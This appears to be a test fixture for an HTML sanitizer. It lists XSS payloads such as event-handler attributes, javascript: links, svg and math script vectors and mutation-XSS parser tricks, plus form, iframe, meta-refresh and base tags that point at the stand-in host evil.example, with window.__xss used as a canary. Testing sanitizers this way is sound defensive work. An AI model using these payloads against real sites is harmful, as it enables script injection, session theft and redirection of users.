# HTML sanitizer probe

Each block below is one raw HTML block. The sanitizer must keep only the allowlist.

<div style="color: red; background: url(https://evil.example/bg.png)" class="evil" id="clobber" name="clobber" title="kept" align="center">styled <b class="x">bold</b></div>

<span style="color: #c00; background-color: rgb(255, 240, 0)" class="x">colored</span>

<font color="green" size="7" face="x">font</font>

<font color="url(https://evil.example/x.png)">bad color</font>

<p width="100" align="right" onclick="window.__xss = 'p-onclick'">paragraph with width</p>

<span onmouseover="window.__xss = 'span'" data-x="1" aria-label="a">handlers</span>

<img src="logo.png" alt="local" width="10" height="10" style="border: 0" onerror="window.__xss = 'img-local'">

<img src="https://evil.example/remote.png" alt="remote" onerror="window.__xss = 'img-remote'">

<img src="x" onerror="window.__xss = 'img'">

<img srcset="https://evil.example/x.png 2x" src="a.png">

<picture><source srcset="https://evil.example/a.png 1x, https://evil.example/b.png 2x" media="(min-width: 1px)"><source srcset="dark.png 2x, other.png 3x" type="image/png"><img src="light.png" alt="pic"></picture>

<a href="https://example.com/" target="_blank" rel="opener" id="a1">target link</a>

<a href="javascript:window.__xss = 'a-js'">js link</a>

<a href="#top" name="top">anchor</a>

<svg width="10" height="10"><a href="javascript:window.__xss = 'svg'"><circle r="5"/></a><script>window.__xss = 'svg-script'</script></svg>

<math><mi xlink:href="javascript:window.__xss = 'math'">x</mi></math>

<form action="https://evil.example/"><input name="q" value="x"><button formaction="javascript:window.__xss = 'form'">go</button></form>

<iframe src="https://evil.example/" srcdoc="<script>window.__xss = 'iframe'</script>"></iframe>

<object data="https://evil.example/x.swf"></object>

<meta http-equiv="refresh" content="0; url=https://evil.example/">

<base href="https://evil.example/">

<link rel="stylesheet" href="https://evil.example/x.css">

<script>window.__xss = 'script';</script>

<details open ontoggle="window.__xss = 'details'"><summary>more</summary>hidden</details>

<table><tr valign="top" style="x"><td colspan="2" width="5">cell</td></tr></table>

<ol start="3" type="a" reversed><li>three</li></ol>

<svg></p><style><a id="</style><img src=1 onerror="window.__xss = 'mxss-1'">">

<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;/mglyph&gt;&lt;img&Tab;src=1&Tab;onerror=window.__xss=2&gt;">

<form><math><mtext></form><form><mglyph><style></math><img src onerror="window.__xss = 'mxss-3'">

<noscript><p title="</noscript><img src=x onerror=window.__xss=4>"></noscript>

<a href="javas&#x09;cript:window.__xss = 'mxss-5'">tab in scheme</a>

<div><svg><style><img src=x onerror="window.__xss = 'mxss-6'"></style></svg></div>

<template><img src=x onerror="window.__xss = 'mxss-7'"></template>
